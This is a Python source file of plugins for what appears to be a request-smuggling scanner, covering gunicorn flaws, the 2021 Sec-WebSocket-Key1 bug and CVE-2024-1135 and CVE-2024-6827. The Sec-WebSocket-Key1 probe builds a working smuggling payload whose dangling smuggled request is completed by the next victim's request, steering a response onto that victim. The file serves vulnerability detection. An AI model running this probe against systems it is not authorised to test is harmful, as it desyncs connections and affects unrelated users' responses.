"""Gunicorn request-smuggling plugins."""
from __future__ import annotations

from ..core import RequestSpec
from ..fingerprint import CVEPlugin, lt, register
from ..oracle import run_sticky_canary

GREN = "https://grenfeldt.dev/2021/04/01/gunicorn-20.0.4-request-smuggling/"


def _ws_key1_probe(target, ctx, cfg, baseline):
    # The 2021 bug: with Sec-WebSocket-Key1 present, gunicorn reads exactly 8
    # body bytes and REJECTS a Content-Length (so we send none). Bytes 9.. are
    # parsed as the next request. We leave the smuggled request's header section
    # dangling so the following victim request completes it -> the back-end acts
    # on GET /<canary> and its response lands on the victim.
    smuggled = (f"GET /{ctx.canary} HTTP/1.1\r\n"
                f"Host: {ctx.host}\r\n"
                f"X-Smug: ").encode()          # dangling: victim finishes the header
    body = b"12345678" + smuggled              # exactly 8 pad bytes + smuggled
    primary = RequestSpec(
        method="POST", path=ctx.path, host_header=ctx.host,
        headers=[("Sec-WebSocket-Key1", "x")],
        body=body,                              # NO Content-Length on purpose
    ).build()
    return run_sticky_canary(target, ctx, primary, cfg,
                             title="Gunicorn Sec-WebSocket-Key1 8-byte body smuggling")


register(CVEPlugin(
    cve="NO-CVE (grenfeldt 2021)",
    product="gunicorn",
    title="Sec-WebSocket-Key1 forces 8-byte body (fixed 20.1.0)",
    affected="gunicorn < 20.1.0",
    references=[GREN],
    needs_sticky=True,
    probe=_ws_key1_probe,
    targets_backend=True,   # gunicorn is the BACK-END: its banner, when visible,
    #                         gates attribution (a generic two-hop desync can also
    #                         reflect the canary, so only credit this bug when the
    #                         stack is plausibly gunicorn-backed or the banner is
    #                         hidden). FRONT CVEs cannot be gated this way.
    version_affected=lambda v: lt(v, "20.1.0"),
))

register(CVEPlugin(
    cve="CVE-2024-1135",
    product="gunicorn",
    title="conflicting Transfer-Encoding treated as chunked",
    affected="gunicorn < 22.0.0",
    references=["https://access.redhat.com/security/cve/cve-2024-1135"],
    mutation_keys=("te.dup_valid_first", "te.dup_valid_last",
                   "te.comma_identity", "te.identity_comma"),
    version_affected=lambda v: lt(v, "22.0.0"),
))

register(CVEPlugin(
    cve="CVE-2024-6827",
    product="gunicorn",
    title="improper Transfer-Encoding header validation",
    affected="gunicorn < 23.0.0",
    references=["https://nvd.nist.gov/vuln/detail/CVE-2024-6827"],
    mutation_keys=("te.trailing_junk", "te.xprefix", "te.quoted", "te.obs_fold"),
    version_affected=lambda v: lt(v, "23.0.0"),
))
